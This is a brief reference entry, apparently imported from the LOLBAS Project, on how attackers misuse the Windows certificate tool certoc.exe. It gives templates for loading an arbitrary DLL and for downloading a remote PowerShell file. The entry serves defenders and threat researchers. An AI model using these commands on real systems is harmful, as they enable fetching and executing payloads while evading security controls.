---
title: "CertOC.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, execute]
---
# CertOC.exe

Used for installing certificates

## How attackers use it
- **Execute** (T1218): Loads the target DLL file
  `certoc.exe -LoadDLL {PATH_ABSOLUTE:.dll}`
- **Download** (T1105): Downloads text formatted files
  `certoc.exe -GetCACAPS {REMOTEURL:.ps1}`

## Normal locations
- `c:\windows\system32\certoc.exe`
- `c:\windows\syswow64\certoc.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
